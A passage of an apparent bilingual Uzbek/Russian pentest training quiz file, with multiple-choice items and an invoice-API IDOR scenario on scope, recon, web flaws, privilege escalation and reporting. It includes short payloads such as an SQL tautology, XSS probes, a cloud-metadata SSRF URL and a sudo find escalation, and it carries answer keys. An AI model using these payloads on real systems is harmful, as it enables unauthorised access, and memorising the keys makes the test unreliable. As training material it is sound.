      probe: { answer: 3,
        q: { uz: 'Mijozning IT menejeri telefonda: "Bemalol, butun tarmoqni tekshiravering", dedi. Shu yetarlimi?', ru: 'IT-менеджер заказчика по телефону сказал: «Смело тестируйте всю сеть». Этого достаточно?' },
        options: { uz: ['Ha, menejer roziligi yetarli', 'Ha, agar qoʻngʻiroq yozib olingan boʻlsa', 'Ha, chunki niyatimiz yaxshi', 'Yoʻq: ruxsat yozma, aniq qamrov bilan va vakolatli shaxs imzosi bilan boʻlishi kerak; tizim uchinchi tomonda (hosting, bulut) boʻlsa, ularning qoidalari ham hisobga olinadi'], ru: ['Да, согласия менеджера хватает', 'Да, если звонок записан', 'Да, ведь намерения добрые', 'Нет: разрешение должно быть письменным, с чётким скоупом и подписью уполномоченного лица; если система у третьей стороны (хостинг, облако), учитываются и её правила'] },
        why: { uz: 'Menejer serverlar egasi boʻlmasligi yoki bunga vakolati boʻlmasligi mumkin. "Butun tarmoq" - bu qamrov emas.', ru: 'Менеджер может не владеть серверами или не иметь полномочий. «Вся сеть» - это не скоуп.' } } },
    { id: 'pt-c2', skill: 'recon', level: 2, answer: 0,
      q: { uz: 'Qaysi biri passiv razvedka?', ru: 'Что из этого пассивная разведка?' },
      options: { uz: ['Sertifikat jurnallaridan (crt.sh) subdomenlarni topish', 'nmap bilan portlarni skanerlash', 'Login formasiga parollar yuborish', 'Saytga fuzzing qilish'], ru: ['Поиск поддоменов в журналах сертификатов (crt.sh)', 'Сканирование портов nmap', 'Перебор паролей в форме входа', 'Фаззинг сайта'] },
      why: { uz: 'Passiv razvedka nishon tizimiga toʻgʻridan-toʻgʻri soʻrov yubormaydi.', ru: 'Пассивная разведка не отправляет запросов напрямую в целевую систему.' },
      probe: { answer: 1,
        q: { uz: 'crt.sh da `vpn-old.client.example` va `dev-api.client.example` topildi. Bu topilma nima uchun qimmatli?', ru: 'В crt.sh нашлись `vpn-old.client.example` и `dev-api.client.example`. Чем ценна эта находка?' },
        options: { uz: ['Ularda yangi sertifikat bor - demak xavfsiz', 'Eski va dev tizimlar koʻpincha unutilgan, yangilanmagan va kuchsiz himoyalangan - qamrovda boʻlsa, ular birinchi nomzodlar', 'Bu shunchaki marketing maʼlumoti', 'Sertifikatli subdomenlarni tekshirib boʻlmaydi'], ru: ['У них свежие сертификаты - значит, безопасны', 'Старые и dev-системы часто забыты, не обновлены и слабо защищены - если они в скоупе, это первые кандидаты', 'Это просто маркетинговая информация', 'Поддомены с сертификатами нельзя тестировать'] },
        why: { uz: 'Sertifikat jurnallari chiqarilgan barcha sertifikatlarni ochiq saqlaydi - unutilgan tizimlar shu yerdan topiladi. Lekin avval ular qamrovda ekanini tasdiqlang.', ru: 'Журналы сертификатов публично хранят все выпущенные сертификаты - забытые системы находят именно там. Но сначала подтвердите, что они в скоупе.' } } },
    { id: 'pt-c3', skill: 'recon', level: 1, answer: 1,
      q: { uz: '`nmap -sV` nima qiladi?', ru: 'Что делает `nmap -sV`?' },
      options: { uz: ['Zaifliklarni avtomatik ekspluatatsiya qiladi', 'Ochiq portlardagi xizmat va versiyalarni aniqlaydi', 'Faqat ping yuboradi', 'Trafikni shifrlaydi'], ru: ['Автоматически эксплуатирует уязвимости', 'Определяет сервисы и версии на открытых портах', 'Только отправляет ping', 'Шифрует трафик'] },
      why: { uz: 'Versiya maʼlum boʻlsa, unga tegishli maʼlum zaifliklarni (CVE) qidirish mumkin.', ru: 'Зная версию, можно искать известные для неё уязвимости (CVE).' },
      probe: { answer: 0,
        q: { uz: '`nmap -sV` `Apache 2.4.49` ni koʻrsatdi. Keyingi toʻgʻri qadam?', ru: '`nmap -sV` показал `Apache 2.4.49`. Верный следующий шаг?' },
        options: { uz: ['Versiyani boshqa usul bilan ham tasdiqlash (banner aldashi mumkin), shu versiyaga oid CVE larni oʻrganish va RoE doirasida xavfsiz tekshirish', 'Internetda topilgan birinchi exploitni darhol ishga tushirish', 'Versiya maʼlum - hisobotga "zaif" deb yozish yetarli', 'Serverga yuklama berib, chidamliligini koʻrish'], ru: ['Подтвердить версию другим способом (баннер может врать), изучить CVE для неё и безопасно проверить в рамках RoE', 'Сразу запустить первый найденный в интернете эксплойт', 'Версия известна - достаточно написать в отчёте «уязвим»', 'Нагрузить сервер и посмотреть на устойчивость'] },
        why: { uz: 'Banner versiyasi baʼzan oʻzgartiriladi yoki tuzatish orqaga koʻchirilgan (backport) boʻladi. Notanish exploit tizimni ishdan chiqarishi mumkin.', ru: 'Версию в баннере иногда меняют, а исправления бывают бэкпортированы. Незнакомый эксплойт может уронить систему.' } } },
    { id: 'pt-c4', skill: 'web', level: 2, answer: 3,
      q: { uz: '`/profile?id=17` ni `id=18` ga almashtirsangiz, boshqa odamning profili ochiladi. Bu qanday zaiflik?', ru: 'Меняете `/profile?id=17` на `id=18` и видите чужой профиль. Что это за уязвимость?' },
      options: { uz: ['XSS', 'CSRF', 'SQL injection', 'IDOR (Broken Access Control)'], ru: ['XSS', 'CSRF', 'SQL injection', 'IDOR (Broken Access Control)'] },
      why: { uz: 'Server soʻralgan obyekt joriy foydalanuvchiga tegishli ekanini tekshirmayapti.', ru: 'Сервер не проверяет, принадлежит ли объект текущему пользователю.' },
      probe: { answer: 2,
        q: { uz: 'Dasturchi: "ID larni UUID ga almashtirdik, endi IDOR yoʻq". Rozimisiz?', ru: 'Разработчик: «Мы заменили ID на UUID, IDOR больше нет». Согласны?' },
        options: { uz: ['Ha, UUID ni taxmin qilib boʻlmaydi', 'Ha, agar API HTTPS orqali ishlasa', 'Yoʻq: UUID havolalar, loglar yoki boshqa API javoblaridan oqib chiqishi mumkin; server baribir har soʻrovda obyekt egasini tekshirishi kerak', 'Yoʻq, chunki UUID juda qisqa'], ru: ['Да, UUID невозможно угадать', 'Да, если API работает по HTTPS', 'Нет: UUID утекают через ссылки, логи или другие ответы API; сервер всё равно должен проверять владельца объекта в каждом запросе', 'Нет, потому что UUID слишком короткий'] },
        why: { uz: 'UUID - yashirish, ruxsat emas. Asosiy sabab - avtorizatsiya tekshiruvi yoʻqligi.', ru: 'UUID - это сокрытие, а не авторизация. Корень проблемы - нет проверки доступа.' } } },
    { id: 'pt-c5', skill: 'web', level: 2, answer: 0,
      q: { uz: 'SQL injection ga qarshi asosiy himoya?', ru: 'Главная защита от SQL injection?' },
      options: { uz: ['Parametrlangan soʻrovlar (prepared statements)', 'Qoʻshtirnoqlarni oʻchirib tashlash', 'WAF ning oʻzi', 'Xato xabarlarini yashirish'], ru: ['Параметризованные запросы (prepared statements)', 'Удалять кавычки', 'Только WAF', 'Скрывать сообщения об ошибках'] },
      why: { uz: 'Parametrlar maʼlumotni koddan ajratadi; qolganlari faqat qoʻshimcha qatlam.', ru: 'Параметры отделяют данные от кода; остальное - лишь дополнительные слои.' },
      probe: { answer: 1,
        q: { uz: 'Nega qoʻshtirnoqlarni olib tashlash (yoki ekranlash) parametrlangan soʻrov oʻrnini bosa olmaydi?', ru: 'Почему удаление кавычек (или экранирование) не заменяет параметризованные запросы?' },
        options: { uz: ['Bosadi, farqi yoʻq', 'Raqamli maydonlarda qoʻshtirnoqsiz ham inyeksiya mumkin (`id=1 OR 1=1`), kodlash nozikliklari esa filtrni aylanib oʻtadi; parametr esa hech qachon kod sifatida bajarilmaydi', 'SQL da qoʻshtirnoq ishlatilmaydi', 'Parametrlangan soʻrovlar shunchaki tezroq'], ru: ['Заменяет, разницы нет', 'В числовых полях инъекция возможна без кавычек (`id=1 OR 1=1`), а тонкости кодировок обходят фильтры; параметр же никогда не исполняется как код', 'Кавычки в SQL не используются', 'Параметризованные запросы просто быстрее'] },
        why: { uz: 'Filtr "yomon belgilar"ni taxmin qiladi; parametr esa maʼlumot va kodni tuzilish darajasida ajratadi.', ru: 'Фильтр угадывает «плохие символы»; параметр разделяет данные и код на уровне структуры.' } } },
    { id: 'pt-c6', skill: 'web', level: 2, answer: 2,
      q: { uz: 'Stored XSS reflected XSS dan nimasi bilan xavfliroq?', ru: 'Чем stored XSS опаснее reflected?' },
      options: { uz: ['U faqat adminlarga taʼsir qiladi', 'U HTTPS ni buzadi', 'Skript serverda saqlanadi va sahifani ochgan har bir kishida ishlaydi', 'Uni topish osonroq'], ru: ['Он влияет только на админов', 'Он ломает HTTPS', 'Скрипт хранится на сервере и выполняется у каждого, кто открыл страницу', 'Его легче найти'] },
      why: { uz: 'Reflected uchun qurbon maxsus havolani bosishi kerak; stored - hech narsa talab qilmaydi.', ru: 'Для reflected жертва должна перейти по особой ссылке; для stored - ничего не нужно.' },
      probe: { answer: 3,
        q: { uz: 'Izoh maydonida stored XSS topdingiz. Uni xavfsiz qanday isbotlaysiz?', ru: 'В поле комментария вы нашли stored XSS. Как безопасно это доказать?' },
        options: { uz: ['Boshqa foydalanuvchilar cookie larini oʻz serverimga yuboradigan skript joylayman', 'Saytning bosh sahifasini oʻzgartirib, skrinshot olaman', 'Hech narsa joylamay, faqat taxminni yozaman', 'Faqat test hisobi koʻradigan joyda `alert(document.domain)` kabi zararsiz yuk bilan tasdiqlayman va keyin uni olib tashlayman'], ru: ['Размещу скрипт, отправляющий cookie других пользователей на мой сервер', 'Изменю главную страницу и сделаю скриншот', 'Ничего не размещу, напишу только предположение', 'Подтвержу безвредной нагрузкой вроде `alert(document.domain)` там, где её видит только тестовая учётка, и потом удалю'] },
        why: { uz: 'Stored XSS haqiqiy foydalanuvchilarga taʼsir qiladi - shuning uchun yuk zararsiz, koʻrinish doirasi tor va izi tozalangan boʻlishi kerak.', ru: 'Stored XSS бьёт по реальным пользователям, поэтому нагрузка безвредна, область видимости узкая, а следы убраны.' } } },
    { id: 'pt-c7', skill: 'reporting', level: 2, answer: 1,
      q: { uz: 'Test paytida qamrovda yoʻq server topildi. Nima qilasiz?', ru: 'Во время теста найден сервер вне скоупа. Ваши действия?' },
      options: { uz: ['Tez tekshirib, hisobotga qoʻshaman', 'Unga tegmayman va mijozga xabar beraman', 'Faqat port skan qilaman', 'Eʼtiborsiz qoldiraman'], ru: ['Быстро проверю и добавлю в отчёт', 'Не трогаю и сообщаю заказчику', 'Только просканирую порты', 'Проигнорирую'] },
      why: { uz: 'Qamrovdan tashqari har qanday harakat ruxsatsiz hisoblanadi.', ru: 'Любое действие вне скоупа считается несанкционированным.' },
      probe: { answer: 0,
        q: { uz: 'Qamrovdagi serverda boshqa hujumchi qoldirgan web-shell topildi. Nima qilasiz?', ru: 'На сервере из скоупа найден веб-шелл, оставленный другим атакующим. Ваши действия?' },
        options: { uz: ['Testni toʻxtatib, RoE dagi favqulodda kontakt orqali mijozga darhol xabar beraman; shell ga tegmayman - u dalil', 'Undan foydalanib, chuqurroq kirib boraman', 'Oʻchirib tashlab, testni davom ettiraman', 'Hisobot oxirida eslatib oʻtaman'], ru: ['Остановлю тест и сразу сообщу заказчику через экстренный контакт из RoE; шелл не трогаю - это улика', 'Воспользуюсь им, чтобы зайти глубже', 'Удалю его и продолжу тест', 'Упомяну в конце отчёта'] },
        why: { uz: 'Bu endi pentest emas, haqiqiy hodisa. Toʻxtash shartlari aynan shunday holatlar uchun yoziladi.', ru: 'Это уже не пентест, а реальный инцидент. Условия остановки пишут именно для таких случаев.' } } },
    { id: 'pt-c8', skill: 'exploit', level: 1, answer: 3,
      q: { uz: '"Privilege escalation" nima?', ru: 'Что такое «privilege escalation»?' },
      options: { uz: ['Parolni tiklash', 'Yangi server qoʻshish', 'Tarmoq tezligini oshirish', 'Oddiy foydalanuvchidan yuqori huquqlarga (root/admin) erishish'], ru: ['Сброс пароля', 'Добавление сервера', 'Ускорение сети', 'Получение более высоких прав (root/admin) из обычного пользователя'] },
      why: { uz: 'Masalan, notoʻgʻri sudo sozlamasi yoki SUID fayl orqali root boʻlish.', ru: 'Например, стать root через неверную настройку sudo или SUID-файл.' },
      probe: { answer: 2,
        q: { uz: '`sudo -l` natijasi: `(ALL) NOPASSWD: /usr/bin/find`. Bu nima uchun xavfli?', ru: '`sudo -l` показывает: `(ALL) NOPASSWD: /usr/bin/find`. Чем это опасно?' },
        options: { uz: ['Xavfli emas: find faqat fayl qidiradi', 'Faqat disk ishlashini sekinlashtiradi', '`find` ning `-exec` parametri istalgan buyruqni root sifatida bajaradi - bu root ga oson yoʻl', 'Parol soʻralmagani uchun hech narsa loglanmaydi'], ru: ['Не опасно: find только ищет файлы', 'Только замедляет работу диска', 'Параметр `-exec` у `find` выполняет любую команду от root - это лёгкий путь к root', 'Раз пароль не спрашивают, ничего не логируется'] },
        why: { uz: 'Koʻp oddiy dasturlar (find, vim, less) buyruq ishga tushira oladi. Ularga sudo ruxsati berish root ga teng.', ru: 'Многие обычные программы (find, vim, less) умеют запускать команды. Разрешение на них через sudo равно root.' } } },
    { id: 'pt-c9', skill: 'reporting', level: 1, answer: 0,
      q: { uz: 'CVSS nima uchun ishlatiladi?', ru: 'Для чего используется CVSS?' },
      options: { uz: ['Zaiflik jiddiyligini standart shkalada baholash uchun', 'Parollarni shifrlash uchun', 'Portlarni skanerlash uchun', 'Loglarni saqlash uchun'], ru: ['Для оценки серьёзности уязвимости по стандартной шкале', 'Для шифрования паролей', 'Для сканирования портов', 'Для хранения логов'] },
      why: { uz: 'CVSS 0-10 ball beradi; u ustuvorlikni belgilashga yordam beradi.', ru: 'CVSS даёт оценку 0-10; это помогает расставить приоритеты.' },
      probe: { answer: 1,
        q: { uz: 'Ikki topilma: A - CVSS 9.8, lekin server internetdan yopiq test stendida; B - CVSS 6.5, mijozlar maʼlumotiga ochiq API. Hisobotda qaysi biri ustuvor?', ru: 'Две находки: A - CVSS 9.8, но сервер в закрытом от интернета тестовом стенде; B - CVSS 6.5, открытый API с данными клиентов. Что приоритетнее в отчёте?' },
        options: { uz: ['A - ball yuqori, demak birinchi', 'B - real kontekstda taʼsir va ehtimollik yuqoriroq; CVSS asosiy bali kontekst bilan birga oʻqiladi', 'Farqi yoʻq, ikkalasi teng', 'Ikkalasi ham hisobotga kirmaydi'], ru: ['A - балл выше, значит первая', 'B - в реальном контексте выше влияние и вероятность; базовый CVSS читают вместе с контекстом', 'Разницы нет, они равны', 'Обе не попадают в отчёт'] },
        why: { uz: 'CVSS bazaviy bali muhitni bilmaydi. Ustuvorlik = zaiflik × kontekst (ochiqlik, maʼlumot qiymati).', ru: 'Базовый CVSS не знает об окружении. Приоритет = уязвимость × контекст (доступность, ценность данных).' } } },
    { id: 'pt-c10', skill: 'networking', level: 1, answer: 2,
      q: { uz: '445/tcp portida odatda qaysi xizmat ishlaydi?', ru: 'Какой сервис обычно работает на порту 445/tcp?' },
      options: { uz: ['HTTPS', 'DNS', 'SMB', 'SSH'], ru: ['HTTPS', 'DNS', 'SMB', 'SSH'] },
      why: { uz: 'SMB - Windows fayl almashinuvi; internetga ochiq boʻlmasligi kerak.', ru: 'SMB - общий доступ к файлам Windows; не должен быть открыт в интернет.' },
      probe: { answer: 0,
        q: { uz: 'Nega internetga ochiq 445 port alohida xavfli hisoblanadi?', ru: 'Почему открытый в интернет порт 445 особенно опасен?' },
        options: { uz: ['SMB da tarixan jiddiy masofaviy zaifliklar boʻlgan (WannaCry ishlatgan EternalBlue) va u fayllar hamda autentifikatsiyaga yoʻl ochadi', 'Port raqami katta boʻlgani uchun', 'U faqat printerlar uchun ishlatiladi', 'Faqat trafik sekinlashadi'], ru: ['В SMB исторически были серьёзные удалённые уязвимости (EternalBlue, которой пользовался WannaCry), и он открывает доступ к файлам и аутентификации', 'Потому что номер порта большой', 'Он используется только принтерами', 'Только замедляется трафик'] },
        why: { uz: 'WannaCry 2017 yilda aynan ochiq 445 orqali dunyo boʻylab tarqaldi. SMB faqat ichki tarmoqda yoki VPN orqali boʻlishi kerak.', ru: 'WannaCry в 2017 году распространился по миру именно через открытый 445. SMB должен быть только во внутренней сети или через VPN.' } } },
    { id: 'pt-c11', skill: 'web', level: 3, answer: 3,
      q: { uz: 'API profilni yangilash soʻrovida `"role"` maydonini ham qabul qiladi. Siz `"role":"admin"` yuborasiz - javob 200, keyingi soʻrovlarda esa admin panel ochiladi. Bu qanday zaiflik?', ru: 'API принимает поле `"role"` в запросе обновления профиля. Вы отправляете `"role":"admin"` - ответ 200, а в следующих запросах открывается админ-панель. Что это за уязвимость?' },
      options: { uz: ['Stored XSS', 'CSRF', 'Rate limit yoʻqligi', 'Mass assignment: server mijozdan kelgan maydonlarni filtrlamay obyektga yozadi - natijada imtiyoz oshirish'], ru: ['Stored XSS', 'CSRF', 'Отсутствие rate limit', 'Mass assignment: сервер записывает в объект поля от клиента без фильтрации - итог: повышение привилегий'] },
      why: { uz: 'Server qaysi maydonlarni foydalanuvchi oʻzgartira olishini oq roʻyxat (allowlist) bilan belgilashi kerak.', ru: 'Сервер должен задавать белым списком (allowlist), какие поля пользователь вправе менять.' },
      probe: { answer: 1,
        q: { uz: 'Qaysi tuzatish sababni yopadi?', ru: 'Какое исправление закрывает причину?' },
        options: { uz: ['Frontend da role maydonini yashirish', 'Serverda yangilanadigan maydonlar uchun allowlist va role ni faqat admin oʻzgartira oladigan alohida endpoint', '"role" soʻzini soʻrovdan regex bilan olib tashlash', 'Javobda role ni koʻrsatmaslik'], ru: ['Спрятать поле role во фронтенде', 'Allowlist обновляемых полей на сервере и отдельный эндпоинт для смены role, доступный только админу', 'Вырезать слово «role» из запроса регуляркой', 'Не показывать role в ответе'] },
        why: { uz: 'Frontend hujumchini toʻxtatmaydi - u soʻrovni oʻzi yasaydi. Qaror serverda boʻlishi kerak.', ru: 'Фронтенд атакующего не остановит - он сам собирает запрос. Решение должно быть на сервере.' } } },
    { id: 'pt-c12', skill: 'exploit', level: 3, answer: 1,
      q: { uz: 'Ilova rasmni URL boʻyicha yuklaydi: `/fetch?url=https://cdn.example/a.png`. Siz `url=http://169.254.169.254/latest/meta-data/` yuborasiz va matn qaytadi. Bu nima va nega jiddiy?', ru: 'Приложение загружает картинку по URL: `/fetch?url=https://cdn.example/a.png`. Вы отправляете `url=http://169.254.169.254/latest/meta-data/` и получаете текст. Что это и почему серьёзно?' },
      options: { uz: ['Open redirect - foydalanuvchini boshqa saytga yuboradi', 'SSRF: server sizning nomingizdan ichki manzillarga murojaat qiladi; bulut metadata xizmatidan vaqtinchalik kirish kalitlari olinishi mumkin', 'Rasm orqali XSS', 'Faqat tezlik muammosi'], ru: ['Open redirect - отправляет пользователя на другой сайт', 'SSRF: сервер обращается к внутренним адресам от вашего имени; из сервиса метаданных облака можно получить временные ключи доступа', 'XSS через картинку', 'Только проблема производительности'] },
      why: { uz: '169.254.169.254 - bulut instansiyasining metadata manzili. SSRF orqali IAM kalitlari oʻgʻirlangan mashhur hodisalar bor.', ru: '169.254.169.254 - адрес метаданных облачного инстанса. Известны громкие утечки IAM-ключей именно через SSRF.' },
      probe: { answer: 2,
        q: { uz: 'Qamrov va RoE ni hisobga olib, SSRF ni qanday tasdiqlaysiz?', ru: 'Как подтвердить SSRF с учётом скоупа и RoE?' },
        options: { uz: ['Metadata dan kalitlarni olib, ular bilan bulutga kirib koʻraman - toʻliq isbot', 'SSRF orqali butun ichki tarmoqni skanerlayman', 'Metadata javob berayotganini (masalan, yoʻllar roʻyxatini) koʻrsataman, kalitlarni olmayman va ishlatmayman, kritik boʻlgani uchun mijozga darhol xabar beraman', 'Hech narsa qilmayman - bu xavfli'], ru: ['Заберу ключи из метаданных и зайду с ними в облако - полное доказательство', 'Просканирую через SSRF всю внутреннюю сеть', 'Покажу, что метаданные отвечают (например, список путей), ключи не забираю и не использую, сразу сообщаю заказчику, так как это критично', 'Ничего не буду делать - это опасно'] },
        why: { uz: 'Bulut akkaunti odatda qamrovda emas. Isbot uchun javob kelganini koʻrsatish yetarli; kalitni ishlatish - ruxsatsiz kirish.', ru: 'Облачный аккаунт обычно вне скоупа. Для доказательства хватит показать ответ; использовать ключ - это несанкционированный доступ.' } } },
    { id: 'pt-c13', skill: 'exploit', level: 3, answer: 0,
      q: { uz: 'Ichki testda bitta Windows xostdan lokal admin hisobining NTLM xeshini oldingiz. Parolni buzib (crack) boʻlmayapti. Xesh baribir nima uchun foydali?', ru: 'Во внутреннем тесте вы получили с Windows-хоста NTLM-хеш локального админа. Взломать пароль не получается. Чем хеш всё равно полезен?' },
      options: { uz: ['Pass-the-hash: NTLM da xeshning oʻzi parol oʻrnida ishlaydi; lokal admin paroli boshqa xostlarda ham bir xil boʻlsa, ularga ham kirish mumkin', 'Foydasiz - parolsiz hech narsa qilib boʻlmaydi', 'Xeshdan parolni har doim teskari hisoblash mumkin', 'Faqat hisobotda chiroyli koʻrinadi'], ru: ['Pass-the-hash: в NTLM сам хеш работает вместо пароля; если пароль локального админа одинаков на других хостах, можно войти и туда', 'Бесполезен - без пароля ничего не сделать', 'Из хеша всегда можно вычислить пароль обратно', 'Просто красиво смотрится в отчёте'] },
      why: { uz: 'Shu sababli har bir xostda noyob lokal admin paroli (masalan, Windows LAPS) - muhim tavsiya.', ru: 'Поэтому уникальный пароль локального админа на каждом хосте (например, Windows LAPS) - важная рекомендация.' },
      probe: { answer: 1,
        q: { uz: 'Hisobotda qaysi tavsiya bu zanjirning sababini yopadi?', ru: 'Какая рекомендация в отчёте закрывает причину этой цепочки?' },
        options: { uz: ['Antivirusni yangilash', 'Har bir xostda noyob lokal admin paroli (LAPS), lokal adminlarning tarmoq orqali kirishini cheklash, imtiyozli hisoblarni ajratish', 'Parollarni har 90 kunda almashtirish', 'NTLM xeshlarini shifrlash'], ru: ['Обновить антивирус', 'Уникальный пароль локального админа на каждом хосте (LAPS), запрет сетевого входа локальным админам, разделение привилегированных учёток', 'Менять пароли каждые 90 дней', 'Шифровать NTLM-хеши'] },
        why: { uz: 'Muammo - bir xil parol va keng huquqlar. Muntazam almashtirish baribir hamma joyda bir xil parolni qoldiradi.', ru: 'Проблема - одинаковый пароль и широкие права. Регулярная смена всё равно оставит везде одинаковый пароль.' } } },
    { id: 'pt-c14', skill: 'reporting', level: 3, answer: 2,
      q: { uz: 'Hisobotdan keyin mijoz: "XSS ni tuzatdik". Qayta test (retest) da nima qilasiz?', ru: 'После отчёта заказчик говорит: «XSS исправили». Что делаете при ретесте?' },
      options: { uz: ['Mijozning soʻziga ishonib, topilmani yopaman', 'Faqat avvalgi aniq yukni sinayman; ishlamasa - "tuzatildi"', 'Avvalgi yuk bilan birga variantlarni ham sinayman (boshqa kodlash, boshqa kontekst, shunga oʻxshash maydonlar) - tuzatish sababni yopganini tekshiraman', 'Qayta test kerak emas - hisobot topshirilgan'], ru: ['Поверю на слово и закрою находку', 'Проверю только прежнюю нагрузку; не сработает - «исправлено»', 'Кроме прежней нагрузки проверю варианты (другая кодировка, другой контекст, похожие поля) - закрыта ли причина', 'Ретест не нужен - отчёт сдан'] },
      why: { uz: 'Koʻpincha faqat aniq yuk bloklanadi (masalan, `<script>` filtri), sabab esa qoladi: `<img onerror=...>` ishlashda davom etadi.', ru: 'Часто блокируют только конкретную нагрузку (например, фильтр `<script>`), а причина остаётся: `<img onerror=...>` продолжает работать.' },
      probe: { answer: 1,
        q: { uz: 'Tuzatish `<script>` soʻzini filtrlashdan iborat ekan. Toʻgʻri tavsiya?', ru: 'Оказалось, исправление - фильтр слова `<script>`. Верная рекомендация?' },
        options: { uz: ['Filtrga yana soʻzlar qoʻshish', 'Chiqishni kontekstga mos kodlash (output encoding), shablon dvigatelining avtomatik ekranlashidan foydalanish va CSP ni qoʻshimcha qatlam sifatida qoʻyish', 'Izohlarni butunlay olib tashlash', 'WAF sotib olish'], ru: ['Добавить в фильтр ещё слов', 'Кодировать вывод по контексту (output encoding), использовать автоэкранирование шаблонизатора и CSP как дополнительный слой', 'Полностью убрать комментарии', 'Купить WAF'] },
        why: { uz: 'Qora roʻyxat doim aylanib oʻtiladi. XSS sababi - maʼlumot HTML ga kod sifatida tushishi; chiqishni kodlash buni yopadi.', ru: 'Чёрный список всегда обходят. Причина XSS - данные попадают в HTML как код; кодирование вывода её закрывает.' } } },
    { id: 'pt-c15', skill: 'recon', level: 3, answer: 1,
      q: { uz: '`nmap -sS` barcha 1000 portni `filtered` deb koʻrsatdi, lekin sayt brauzerda 443 portda ochiladi. Sabab nima boʻlishi mumkin?', ru: '`nmap -sS` показал все 1000 портов как `filtered`, но сайт открывается в браузере на 443. В чём может быть причина?' },
      options: { uz: ['Sayt aslida ishlamayapti', 'Oradagi fayrvol yoki IPS skanerni aniqlab, javob bermayapti yoki IP ingizni bloklagan; tezlikni pasaytirib, kelishuvga koʻra IP ni oq roʻyxatga kiritishni soʻrash kerak', 'nmap faqat Linux serverlarni koʻradi', '443 port nmap bilan skanerlanmaydi'], ru: ['Сайт на самом деле не работает', 'Промежуточный фаервол или IPS распознал сканирование и не отвечает или заблокировал ваш IP; снизить скорость и по договорённости попросить внести IP в белый список', 'nmap видит только Linux-серверы', 'Порт 443 nmap не сканирует'] },
      why: { uz: 'Natijani oʻqishda oraliq qurilmalarni hisobga oling. "filtered" - "yopiq" degani emas: paketlar javobsiz qolgan.', ru: 'Читая результат, учитывайте промежуточные устройства. «filtered» - не «закрыт»: пакеты остались без ответа.' },
      probe: { answer: 3,
        q: { uz: '"filtered" va "closed" ning farqi nima?', ru: 'Чем «filtered» отличается от «closed»?' },
        options: { uz: ['Farqi yoʻq, ikkalasi ham "yopiq"', 'filtered - port ochiq, lekin parol bilan himoyalangan', 'closed - xost umuman oʻchirilgan', 'closed - xost RST bilan javob berdi (xost bor, port yopiq); filtered - javob kelmadi yoki ICMP taqiq keldi, odatda fayrvol tufayli'], ru: ['Ничем, оба - «закрыт»', 'filtered - порт открыт, но защищён паролем', 'closed - хост вообще выключен', 'closed - хост ответил RST (хост есть, порт закрыт); filtered - ответа нет или пришёл ICMP-запрет, обычно из-за фаервола'] },
        why: { uz: 'closed portlar ham foydali: ular xost tirik ekanini va fayrvol uni oʻtkazayotganini koʻrsatadi.', ru: 'Закрытые порты тоже полезны: они показывают, что хост жив и фаервол его пропускает.' } } },
  ],
  scenarios: [
    {
      id: 'pt-s1',
      title: { uz: 'Hisob-fakturalar API si', ru: 'API счетов' },
      context: {
        uz: `Siz mijozning veb-ilovasini tekshiryapsiz (qamrovda). Test hisobingiz bilan:

\`\`\`
GET /api/invoices?id=1043
Authorization: Bearer <test_user_A>
→ 200 {"id":1043,"owner":"test_user_A","amount":120.00}

GET /api/invoices?id=1042
Authorization: Bearer <test_user_A>
→ 200 {"id":1042,"owner":"m.karimova","address":"Toshkent, ...","amount":4800.00}
\`\`\`

Hisob-faktura raqamlari ketma-ket.`,
        ru: `Вы тестируете веб-приложение заказчика (в скоупе). С вашей тестовой учёткой:

\`\`\`
GET /api/invoices?id=1043
Authorization: Bearer <test_user_A>
→ 200 {"id":1043,"owner":"test_user_A","amount":120.00}

GET /api/invoices?id=1042
Authorization: Bearer <test_user_A>
→ 200 {"id":1042,"owner":"m.karimova","address":"Ташкент, ...","amount":4800.00}
\`\`\`

Номера счетов идут подряд.`,
      },
      steps: [
        { skill: 'web', answer: 1,
          q: { uz: 'Bu qanday zaiflik?', ru: 'Что это за уязвимость?' },
          options: { uz: ['SQL injection', 'IDOR - obyekt darajasida ruxsat tekshirilmaydi', 'XSS', 'Muammo yoʻq, API shunday ishlaydi'], ru: ['SQL injection', 'IDOR - нет проверки доступа на уровне объекта', 'XSS', 'Проблемы нет, API так и работает'] },
          why: { uz: 'A foydalanuvchisi boshqa mijozning hisob-fakturasini oldi.', ru: 'Пользователь A получил счёт другого клиента.' },
          evidence: null },
        { skill: 'reporting', answer: 3,
          q: { uz: 'Zaiflikni qanchalik chuqur tasdiqlaysiz?', ru: 'Насколько глубоко будете подтверждать?' },
          options: { uz: ['Barcha hisob-fakturalarni skript bilan yuklab olaman - toʻliq isbot uchun', 'Hech narsa qilmayman, taxmin yetarli', 'Mijoz maʼlumotini oʻzgartirib koʻraman', 'Ikkinchi test hisobi (B) bilan minimal tasdiqlayman, haqiqiy mijoz maʼlumotlarini saqlamayman'], ru: ['Скачаю все счета скриптом - для полного доказательства', 'Ничего, предположения достаточно', 'Попробую изменить данные клиента', 'Минимально подтвержу со второй тестовой учёткой (B), реальные данные клиентов не сохраняю'] },
          why: { uz: 'Isbot uchun minimal kirish yetarli; ommaviy yuklab olish - haqiqiy maʼlumotlar oqishi.', ru: 'Для доказательства хватает минимального доступа; массовая выгрузка - это реальная утечка.' },
          evidence: {
            uz: `Mijoz bilan kelishilgan RoE dan:

> "Haqiqiy mijozlar maʼlumotlarini yuklab olish, saqlash va oʻzgartirish taqiqlanadi. Test hisoblari: \`test_user_A\`, \`test_user_B\`."`,
            ru: `Из согласованных с заказчиком RoE:

> «Скачивать, хранить и изменять данные реальных клиентов запрещено. Тестовые учётки: \`test_user_A\`, \`test_user_B\`».`,
          },
          consequence: { uz: 'Siz javobni normal deb hisoblab, keyingi endpointga oʻtdingiz. Keyinroq jamoadoshingiz xuddi shu soʻrovda boshqa mijozning manzilini koʻrdi - topilma oʻtkazib yuborilishiga oz qoldi.', ru: 'Вы сочли ответ нормальным и перешли к следующему эндпоинту. Позже коллега увидел в том же запросе адрес чужого клиента - находку чуть не пропустили.' } },
        { skill: 'reporting', answer: 0,
          q: { uz: 'Jiddiyligini qanday belgilaysiz?', ru: 'Какую серьёзность поставите?' },
          options: { uz: ['Yuqori: har qanday mijozning shaxsiy va moliyaviy maʼlumoti oshkor', 'Past: faqat oʻqish mumkin', 'Informational', 'Oʻrta: faqat bitta yozuv koʻrildi'], ru: ['Высокая: раскрыты личные и финансовые данные любого клиента', 'Низкая: можно только читать', 'Informational', 'Средняя: видна только одна запись'] },
          why: { uz: 'ID lar ketma-ket - demak barcha yozuvlar bir xil tarzda ochiq.', ru: 'ID последовательные - значит, все записи открыты так же.' },
          evidence: {
            uz: `Tasdiqlash natijasi va API hujjati:

